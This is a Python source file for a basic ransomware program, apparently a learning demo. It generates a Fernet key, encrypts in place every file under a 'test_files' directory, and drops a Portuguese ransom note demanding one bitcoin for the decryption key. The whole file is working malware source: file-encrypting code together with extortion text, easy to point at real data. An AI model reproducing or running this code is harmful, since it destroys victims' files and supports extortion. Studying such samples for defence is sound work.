import os

from cryptography.fernet import Fernet


def generate_key():
    key = Fernet.generate_key()
    with open("key.key", "wb") as key_file:
        key_file.write(key)


def load_key():
    return open("key.key", "rb").read()


def encrypt_file(local_file, key):
    f = Fernet(key)
    with open(local_file, "rb") as file:
        data = file.read()
    encrypted_data = f.encrypt(data)
    with open(local_file, "wb") as file:
        file.write(encrypted_data)


def find_files(directory):
    li = []

    for root, _, files in os.walk(directory):
        for name in files:
            path = os.path.join(root, name)
            if name != "ransoware.py" and not name.endswith(".key"):
                li.append(path)
    return li


def generate_recover_message():
    with open("LEIA ISSO.txt", "wb") as local_file:
        local_file.write("Seus arquivos foram criptografados\n".encode("utf-8"))
        local_file.write(
            "Envie 1 bitcoin para o endereço X e envie o comprovante\n".encode("utf-8")
        )
        local_file.write(
            "Depois disso, enviaremos a chave para você recuperar seus dados".encode(
                "utf-8"
            )
        )


def main():
    generate_key()
    key = load_key()
    local_files = find_files("test_files")
    for local_files in local_files:
        encrypt_file(local_files, key)
    generate_recover_message()
    print("Ransoware executado")


if __name__ == "__main__":
    main()
